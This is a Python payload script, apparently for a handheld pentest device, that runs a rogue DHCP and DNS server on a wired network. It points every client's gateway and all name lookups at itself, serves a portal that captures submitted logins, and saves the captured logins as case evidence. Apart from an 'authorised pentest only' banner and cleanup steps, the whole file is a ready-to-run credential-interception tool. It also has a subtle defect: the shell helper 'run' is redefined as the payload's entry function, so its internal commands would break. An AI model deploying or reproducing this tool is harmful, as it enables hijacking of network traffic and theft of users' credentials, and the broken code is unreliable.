#!/usr/bin/env python3
"""Rogue DHCP/DNS portal over a wired segment.

Hands out addresses from the card, points DNS at the card and serves a local
credential-capture portal. Everything is explicit: the operator confirms the
router address before anything is changed, and Esc stops both daemons, removes
the added address and restores DHCP. Evidence is written to the active case.

Authorised penetration tests only.
"""

import datetime
import ipaddress
import json
import os
import re
import shutil
import signal
import time
from pathlib import Path

TITLE = "Rogue Portal"
VERSION = "1.0.0"

DATA = Path(os.environ.get(
    "DARKCARD_DATA", str(Path.home() / ".local/share/darkcard")))
LOCAL = DATA / "ethernet" / "eth-rogue-dhcp"
PORTAL = Path(__file__).with_name("portal.py")

IFACE_RE = re.compile(r"^[A-Za-z0-9_.:@-]+$")
IPV4_RE = re.compile(r"^\d{1,3}(?:\.\d{1,3}){3}$")
LOGIN_MARKER = '"fields"'

LIVE = {"dnsmasq": 0, "portal": 0, "iface": "", "router": ""}


# -- helpers ----------------------------------------------------------------

def quote(value: object) -> str:
    text = str(value)
    return "'" + text.replace("'", "'\\''") + "'"


def run(command: str, seconds: int = 15) -> str:
    try:
        return os.popen(f"timeout {seconds} {command} 2>&1").read()
    except OSError:
        return ""


def stamp() -> str:
    return datetime.datetime.now().strftime("%Y%m%dT%H%M%S")


def ensure_dir() -> None:
    LOCAL.mkdir(parents=True, exist_ok=True)


def valid_ip(value: str) -> bool:
    if not IPV4_RE.match(value):
        return False
    return all(0 <= int(part) <= 255 for part in value.split("."))


def has_tool(name: str) -> bool:
    return "yes" in run(
        f"command -v {quote(name)} >/dev/null 2>&1 && echo yes", 5)


def iface() -> str:
    out = run("ip -br link show", 8)
    for line in out.splitlines():
        name = line.split()[0] if line.split() else ""
        if name.startswith(("eth", "en")) and IFACE_RE.match(name):
            return name
    return "eth0"


def ask_ip(api, initial: str = "") -> str:
    text = initial
    while True:
        api.screen("ROUTER IP", [
            f"IP: {text or '_'}",
            "TYPE 0-9 .  BS DEL",
            "OK SAVE  ESC BACK",
        ], "PRIVATE IPV4 ADDRESS")
        key = api.read_key(0.15)
        if key in ("esc", "z", "h"):
            return ""
        if key == "bs":
            text = text[:-1]
        elif key == "ok":
            return text if valid_ip(text) else ""
        elif (key.isdigit() or key == ".") and len(text) < 15:
            text += key


def start_process(script: str, log: Path, pidfile: Path) -> int:
    ensure_dir()
    try:
        pidfile.unlink(missing_ok=True)
    except OSError:
        pass
    inner = f"echo $$ > {quote(pidfile)}; exec {script}"
    os.popen(f"setsid sh -c {quote(inner)} >> {quote(log)} 2>&1 &").read()
    for _ in range(30):
        try:
            pid = int(pidfile.read_text().strip())
            if pid > 1:
                return pid
        except (OSError, ValueError):
            pass
        time.sleep(0.1)
    return 0


def stop_process(pid: int) -> None:
    if pid <= 1:
        return
    try:
        os.killpg(pid, signal.SIGTERM)
    except OSError:
        try:
            os.kill(pid, signal.SIGTERM)
        except OSError:
            pass
    for _ in range(20):
        try:
            os.killpg(pid, 0)
        except OSError:
            return
        time.sleep(0.1)
    try:
        os.killpg(pid, signal.SIGKILL)
    except OSError:
        pass


def evidence_dir() -> Path:
    try:
        import case
        if case.active():
            target = case.path("evidence")
            target.mkdir(parents=True, exist_ok=True)
            return target
    except (ImportError, RuntimeError, OSError, AttributeError):
        pass
    target = LOCAL / "evidence"
    target.mkdir(parents=True, exist_ok=True)
    return target


def record_evidence(path: Path, kind: str = "capture") -> None:
    try:
        import case
        if case.active():
            case.record(kind, path, {"tool": TITLE, "time": stamp()})
    except (ImportError, RuntimeError, OSError, ValueError, TypeError,
            AttributeError):
        pass


def write_dnsmasq_conf(iface: str, router: str, conf: Path, log: Path) -> bool:
    try:
        net = ipaddress.IPv4Network(f"{router}/24", strict=False)
        low = str(net.network_address + 10)
        high = str(net.network_address + 100)
        lines = [
            f"interface={iface}",
            "bind-interfaces",
            f"listen-address={router}",
            f"dhcp-range={low},{high},255.255.255.0,12h",
            f"dhcp-option=3,{router}",
            f"dhcp-option=6,{router}",
            f"address=/#/{router}",
            "no-resolv",
            "port=53",
            "log-dhcp",
            f"log-facility={log}",
        ]
        conf.write_text("\n".join(lines) + "\n", encoding="utf-8")
        return True
    except (OSError, ValueError, ipaddress.AddressValueError):
        return False


def restore_dhcp(iface: str) -> None:
    """Undo the static address and return the interface to its normal lease."""
    if has_tool("nmcli"):
        run(f"sudo -n nmcli device reapply {quote(iface)}", 20)
        run(f"sudo -n nmcli device connect {quote(iface)}", 20)
    elif has_tool("dhclient"):
        run(f"sudo -n dhclient -nw {quote(iface)}", 20)
    else:
        run(f"sudo -n ifdown {quote(iface)}", 15)
        run(f"sudo -n ifup {quote(iface)}", 25)


def count_lines(path: Path, needle: str) -> int:
    try:
        return len([line for line in
                    path.read_text(encoding="utf-8", errors="replace").splitlines()
                    if needle in line])
    except OSError:
        return 0


def live_lines(started: float, portal_log: Path, dns_log: Path) -> list[str]:
    return [
        f"RUNNING {int(time.monotonic() - started)}s",
        f"GW {LIVE['router']}  {LIVE['iface']}",
        f"CLIENTS {count_lines(dns_log, 'DHCPACK')}",
        f"LOGINS {count_lines(portal_log, LOGIN_MARKER)}",
        "ESC STOP + RESTORE DHCP",
    ]


def save_evidence(api, session: str, started: float, portal_log: Path,
                  dns_log: Path, conf: Path) -> None:
    dest = evidence_dir()
    for source, label in ((portal_log, "logins"), (dns_log, "dhcp"),
                          (conf, "dnsmasq.conf")):
        try:
            target = dest / f"rogue-{session}-{label}"
            shutil.copy2(source, target)
            record_evidence(target)
        except OSError:
            pass
    logins = count_lines(portal_log, LOGIN_MARKER)
    summary = {
        "tool": "eth-rogue-dhcp",
        "title": TITLE,
        "time": datetime.datetime.now().isoformat(timespec="seconds"),
        "interface": LIVE["iface"],
        "router": LIVE["router"],
        "duration_seconds": round(time.monotonic() - started, 1),
        "logins": logins,
        "dhcp_acks": count_lines(dns_log, "DHCPACK"),
        "evidence_dir": str(dest),
    }
    try:
        path = dest / f"rogue-{session}-summary.json"
        path.write_text(json.dumps(summary, indent=2) + "\n", encoding="utf-8")
        record_evidence(path, "summary")
    except OSError:
        pass
    api.message([f"LOGINS {logins}", f"SAVED {dest.name}",
                 "DHCP RESTORE SENT"], 7)


# -- payload ----------------------------------------------------------------

def run(api) -> None:
    api.screen(TITLE, [
        "AUTHORISED PENTEST ONLY",
        "Rogue DHCP + DNS + portal",
        "Captures submitted logins",
        "Runs until ESC",
        "",
        "OK CONFIGURE   ESC BACK",
    ], "WIRED SEGMENT")
    if api.read_key(0.15) != "ok":
        return

    name = iface()
    router = str(api.param("router", "10.99.0.1") or "10.99.0.1")
    while True:
        api.screen(TITLE, [
            f"IFACE  {name}",
            f"GW     {router}",
            "PORT   80  DNS 53",
            "1 EDIT GW  OK START",
            "ESC BACK",
        ], "EXPLICIT START REQUIRED")
        key = api.read_key(0.15)
        if key in ("esc", "bs", "z", "h"):
            return
        if key == "1":
            edited = ask_ip(api, router)
            if edited:
                router = edited
                api.set_param(router=router)
            continue
        if key == "ok":
            break

    ensure_dir()
    session = stamp()
    conf = LOCAL / f"dnsmasq-{session}.conf"
    dns_log = LOCAL / f"dnsmasq-{session}.log"
    portal_log = LOCAL / f"portal-{session}.jsonl"
    dns_pidfile = LOCAL / "dnsmasq.pid"
    portal_pidfile = LOCAL / "portal.pid"
    if not write_dnsmasq_conf(name, router, conf, dns_log):
        api.message(["BAD ROUTER ADDRESS"], 5)
        return

    run(f"sudo -n ip link set dev {quote(name)} up", 8)
    run(f"sudo -n ip addr flush dev {quote(name)}", 12)
    added = "yes" in run(
        f"sudo -n ip addr add {router}/24 dev {quote(name)} "
        "&& echo yes", 12)
    if not added:
        api.message(["STATIC IP FAILED", f"IFACE {name}"], 6)
        restore_dhcp(name)
        return
    LIVE.update(iface=name, router=router)

    dns_pid = start_process(
        "sudo -n dnsmasq --conf-file=" + quote(conf) + " --no-daemon",
        dns_log, dns_pidfile)
    portal_pid = 0
    if PORTAL.is_file():
        portal_pid = start_process(
            "sudo -n python3 " + quote(PORTAL) +
            " --port 80 --log " + quote(portal_log) +
            " --router " + quote(router),
            LOCAL / f"portal-{session}.log", portal_pidfile)
    LIVE.update(dnsmasq=dns_pid, portal=portal_pid)
    if not dns_pid and not portal_pid:
        run(f"sudo -n ip addr del {router}/24 dev {quote(name)}", 8)
        restore_dhcp(name)
        api.message(["PORTAL START FAILED"], 6)
        return

    started = time.monotonic()
    try:
        while True:
            api.screen(TITLE, live_lines(started, portal_log, dns_log),
                       "ESC STOP + SAVE")
            if api.read_key(0.15) in ("esc", "bs", "z", "h"):
                break
    finally:
        stop_process(portal_pid)
        stop_process(dns_pid)
        LIVE.update(dnsmasq=0, portal=0)
        run(f"sudo -n ip addr del {router}/24 dev {quote(name)}", 8)
        restore_dhcp(name)
        time.sleep(0.4)
    save_evidence(api, session, started, portal_log, dns_log, conf)
